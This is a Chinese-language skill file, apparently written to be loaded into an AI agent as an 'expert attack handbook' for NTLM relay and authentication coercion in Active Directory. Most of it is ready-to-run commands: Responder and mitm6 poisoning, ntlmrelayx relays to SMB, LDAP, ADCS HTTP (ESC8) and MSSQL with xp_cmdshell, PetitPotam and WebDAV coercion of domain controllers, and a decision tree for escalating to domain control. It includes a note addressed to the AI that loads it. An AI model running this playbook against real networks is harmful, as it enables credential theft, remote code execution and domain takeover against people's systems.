---
name: ntlm-relay-coercion
description: >-
  NTLM 中继与认证强制手册。在捕获并中继 NTLM 认证以通过 SMB、LDAP、HTTP 或 MSSQL 中继目标提升权限时使用，并结合 PetitPotam、PrinterBug 及其他强制方法。
---

# SKILL: NTLM 中继与认证强制 — 专家攻击手册

> **AI 加载说明**：专家级 NTLM 中继与强制技术。涵盖到 SMB/LDAP/HTTP/MSSQL 的中继、签名要求、Responder 投毒、mitm6、跨协议中继、WebDAV 强制以及所有主要强制方法。基础模型容易遗漏签名/EPA 要求与跨协议中继限制。

## 0. 相关路由

在深入之前，考虑加载：

- [active-directory-certificate-services](../active-directory-certificate-services/SKILL.md) 用于 ESC8（中继到 ADCS 注册）
- [active-directory-acl-abuse](../active-directory-acl-abuse/SKILL.md) 用于通过 LDAP 中继修改 ACL（RBCD、shadow creds）
- [active-directory-kerberos-attacks](../active-directory-kerberos-attacks/SKILL.md) 用于中继成功后的 Kerberos 攻击
- [windows-lateral-movement](../windows-lateral-movement/SKILL.md) 用于中继后的横向移动

### 高级参考

当你需要以下内容时，也加载 [COERCION_METHODS.md](./COERCION_METHODS.md)：
- 详细的强制方法对比（PetitPotam、PrinterBug、DFSCoerce 等）
- RPC 函数级细节与前提条件
- Coercer 工具的用法与发现

---

## 1. NTLM 中继基础

```
Victim          Attacker (relay)         Target
  │                 │                      │
  │── NTLM Auth ──→│                      │  (1) Victim authenticates (coerced/poisoned)
  │                 │── Forward Auth ─────→│  (2) Attacker relays to target
  │                 │←─ Challenge ──────── │  (3) Target sends challenge
  │←─ Challenge ────│                      │  (4) Attacker forwards challenge to victim
  │── Response ────→│                      │  (5) Victim computes response
  │                 │── Forward Response ─→│  (6) Attacker relays response to target
  │                 │←─ Authenticated! ────│  (7) Target accepts → attacker has session
```

### NTLMv1 与 NTLMv2

| 特性 | NTLMv1 | NTLMv2 |
|---|---|---|
| 安全性 | 弱（可爆破为 NTLM 哈希） | 较强（但仍可中继） |
| 中继 | 是 | 是 |
| 爆破为哈希 | 是（彩虹表、crack.sh） | 仅离线暴力破解 |
| 降级 | 通过 Responder `--lm` 强制 | 现代 Windows 的默认值 |

---

## 2. 中继目标矩阵

| 目标协议 | 可获得的能力 | 默认是否要求签名？ | EPA/通道绑定？ |
|---|---|---|---|
| **SMB** | 命令执行（若为管理员）、文件访问 | **DC：是**，工作站：否 | 否 |
| **LDAP** | ACL 修改、RBCD、shadow creds、添加计算机 | **DC：否**（协商） | 否（除非已配置） |
| **LDAPS** | 与 LDAP 相同，但加密 | N/A | **是**（通道绑定） |
| **HTTP (ADCS)** | 证书注册（ESC8） | 否 | 取决于配置 |
| **MSSQL** | SQL 查询、xp_cmdshell | 否 | 否 |
| **IMAP/SMTP** | 邮件访问 | 否 | 否 |
| **RPC** | 多种（ESC11 的 CA 注册） | 视情况而定 | 否 |

### 签名检查

```bash
# Check SMB signing on target
crackmapexec smb TARGET_IP --gen-relay-list relay_targets.txt
# Outputs hosts WITHOUT required SMB signing

# Nmap SMB signing check
nmap -p 445 --script smb2-security-mode TARGET_RANGE
```

---

## 3. RESPONDER — 凭据捕获

### LLMNR/NBT-NS/WPAD/mDNS 投毒

```bash
# Start Responder (capture mode — don't relay, just capture hashes)
responder -I eth0 -dwP

# Analyze mode (passive, no poisoning)
responder -I eth0 -A

# Key protocols poisoned:
# LLMNR (UDP 5355) — Link-Local Multicast Name Resolution
# NBT-NS (UDP 137)  — NetBIOS Name Service
# WPAD              — Web Proxy Auto-Discovery (proxy config)
# mDNS (UDP 5353)   — Multicast DNS
```

### Responder + 中继（不捕获，改为中继）

```bash
# Disable HTTP and SMB servers in Responder (ntlmrelayx will handle them)
# Edit /etc/responder/Responder.conf: set HTTP and SMB to Off

# Start Responder for poisoning only
responder -I eth0 -dwP

# Start ntlmrelayx for relay
ntlmrelayx.py -tf targets.txt -smb2support
```

---

## 4. NTLMRELAYX — 中继执行

### 中继到 SMB（管理员执行）

```bash
# Execute command on targets (requires admin privs on target)
ntlmrelayx.py -tf targets.txt -smb2support -c "whoami"

# Dump SAM hashes
ntlmrelayx.py -tf targets.txt -smb2support

# Interactive SOCKS proxy (maintain sessions)
ntlmrelayx.py -tf targets.txt -smb2support -socks
# Then: proxychains smbclient //TARGET/C$ -U DOMAIN/user
```

### 中继到 LDAP（ACL 修改）

```bash
# Automatic RBCD (delegate-access)
ntlmrelayx.py -t ldap://DC_IP --delegate-access -smb2support

# Escalate via shadow credentials
ntlmrelayx.py -t ldap://DC_IP --shadow-credentials -smb2support

# Add computer account
ntlmrelayx.py -t ldap://DC_IP --add-computer FAKE01 P@ss123 -smb2support

# Dump domain info
ntlmrelayx.py -t ldap://DC_IP -smb2support --dump-domain
```

### 中继到 ADCS HTTP（ESC8）

```bash
ntlmrelayx.py -t http://CA_HOST/certsrv/certfnsh.asp -smb2support \
  --adcs --template DomainController

# Use with coercion to relay DC auth → get DC certificate
```

### 中继到 MSSQL

```bash
ntlmrelayx.py -t mssql://SQL_HOST -smb2support -q "SELECT system_user; EXEC xp_cmdshell 'whoami'"
```

---

## 5. MITM6 — IPv6 DNS 接管

```bash
# mitm6 exploits IPv6 auto-configuration to become DNS server
mitm6 -d domain.com

# Combined with ntlmrelayx
ntlmrelayx.py -6 -t ldap://DC_IP -wh fake-wpad.domain.com --delegate-access -smb2support

# Flow:
# 1. mitm6 sends DHCPv6 replies → victim gets attacker as IPv6 DNS
# 2. Victim queries WPAD → attacker responds
# 3. NTLM auth triggered → relayed to LDAP
# 4. RBCD or shadow credentials set on victim computer
```

---

## 6. 跨协议中继

### SMB → LDAP

捕获 SMB 认证，中继到 LDAP（要求未强制实施 LDAP 签名）。

```bash
# Coerce SMB auth from DC, relay to LDAP on same or different DC
ntlmrelayx.py -t ldap://DC02_IP --delegate-access -smb2support

# Trigger coercion (attacker receives SMB auth)
PetitPotam.py ATTACKER_IP DC01_IP
```

**限制**：如果源端使用表明中继的 SMB 签名协商，SMB → LDAP 中继会失败。

### WebDAV → LDAP

来自工作站的 WebDAV 通过 HTTP 发送 NTLM → 可中继到 LDAP（不存在签名问题）。

```bash
# WebDAV coercion sends HTTP-based NTLM (no SMB signing concern)
ntlmrelayx.py -t ldap://DC_IP --delegate-access -smb2support

# Coerce via WebDAV (workstation must have WebClient service running)
# Use @ATTACKER_PORT format to force WebDAV
PetitPotam.py ATTACKER@80/test WORKSTATION_IP
```

---

## 7. 基于 WEBDAV 的强制

WebClient 服务（WebDAV）把 SMB 类型的强制转换为基于 HTTP 的 NTLM。

```bash
# Check if WebClient is running (port 80 listener or service query)
crackmapexec smb TARGET -u user -p pass -M webdav

# Start WebDAV coercion (from workstation, not server)
# Force target to authenticate via HTTP:
# Use UNC path format: \\ATTACKER@PORT\share
```

**关键优势**：基于 HTTP 的 NTLM 可避开 SMB 签名要求。

---

## 8. NTLM 中继决策树

```
Want to relay NTLM authentication
│
├── What auth can you capture?
│   ├── Responder poisoning (passive, wait for queries)
│   ├── mitm6 (DHCPv6 DNS takeover, periodic)
│   └── Active coercion → load COERCION_METHODS.md
│
├── What target to relay to?
│   │
│   ├── Need code execution?
│   │   ├── SMB target without signing → ntlmrelayx to SMB (§4)
│   │   └── MSSQL target → ntlmrelayx to MSSQL + xp_cmdshell (§4)
│   │
│   ├── Need domain escalation?
│   │   ├── LDAP signing not enforced?
│   │   │   ├── Relay to LDAP → RBCD (§4)
│   │   │   ├── Relay to LDAP → shadow credentials (§4)
│   │   │   └── Relay to LDAP → add computer + delegate (§4)
│   │   └── LDAP signing enforced?
│   │       └── Relay to ADCS HTTP (ESC8) → certificate (§4)
│   │
│   └── Need certificate?
│       └── Relay to ADCS HTTP/RPC → ESC8/ESC11 (§4)
│
├── Source is SMB-based?
│   ├── Target is SMB → check signing (§2)
│   ├── Target is LDAP → may work (cross-protocol, §6)
│   └── Target is HTTP → works (cross-protocol)
│
├── Source is HTTP-based (WebDAV)?
│   └── Relay to any target (no signing issues, §6/§7)
│
└── Relay fails?
    ├── Check signing requirements (§2)
    ├── Check EPA/channel binding
    ├── Try cross-protocol (SMB → LDAP)
    └── Try WebDAV coercion (avoids SMB signing)
```
